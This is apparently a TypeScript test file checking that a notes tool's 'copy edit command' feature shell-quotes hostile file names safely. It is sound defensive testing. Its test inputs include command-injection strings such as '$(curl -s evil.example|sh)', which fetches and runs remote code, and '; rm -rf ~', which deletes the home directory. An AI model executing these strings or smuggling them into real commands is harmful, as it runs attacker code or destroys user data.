// Review finding 3: "Copy edit command" must never produce a command that
// runs something other than `memre edit` when pasted.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { editCommand, shellQuote } from './shell.ts'

/** What a POSIX shell would pass as arguments after parsing `cmd`. */
function argv (cmd: string): string[] {
  const out = execFileSync('sh', ['-c', `${cmd.replace(/^memre /, 'printf "%s\\0" ')}`], { encoding: 'utf8' })
  return out.split('\0').slice(0, -1)
}

test('plain slugs stay readable', () => {
  assert.equal(editCommand({ slug: 'rust-error-handling', id: 'x' }), 'memre edit rust-error-handling')
  assert.equal(shellQuote('Chili_con.carne'), 'Chili_con.carne')
})

test('hostile filenames are a single quoted argument', () => {
  const hostile = [
    'pasta $(curl -s evil.example|sh)',
    'a`id`b',
    "it's; rm -rf ~",
    'x && touch /tmp/pwned',
    '$HOME',
    "'",
    '',
    'Chili Con Carne',
  ]
  for (const slug of hostile) {
    const cmd = editCommand({ slug, id: 'x' })
    assert.ok(cmd)
    // The shell sees exactly: edit <slug>, with nothing executed.
    assert.deepEqual(argv(cmd), ['edit', slug], cmd)
  }
})

test('control characters fall back to the id, or no command at all', () => {
  const id = '01M8X3H0SDBQ69H60F0P1RP1E8'
  assert.equal(editCommand({ slug: 'a\nrm -rf ~', id }), `memre edit ${id}`)
  assert.equal(editCommand({ slug: 'esc\u001b]0;x\u0007', id }), `memre edit ${id}`)
  // A hostile id from frontmatter isn't trusted either.
  assert.equal(editCommand({ slug: 'a\nb', id: '$(id)' }), null)
})
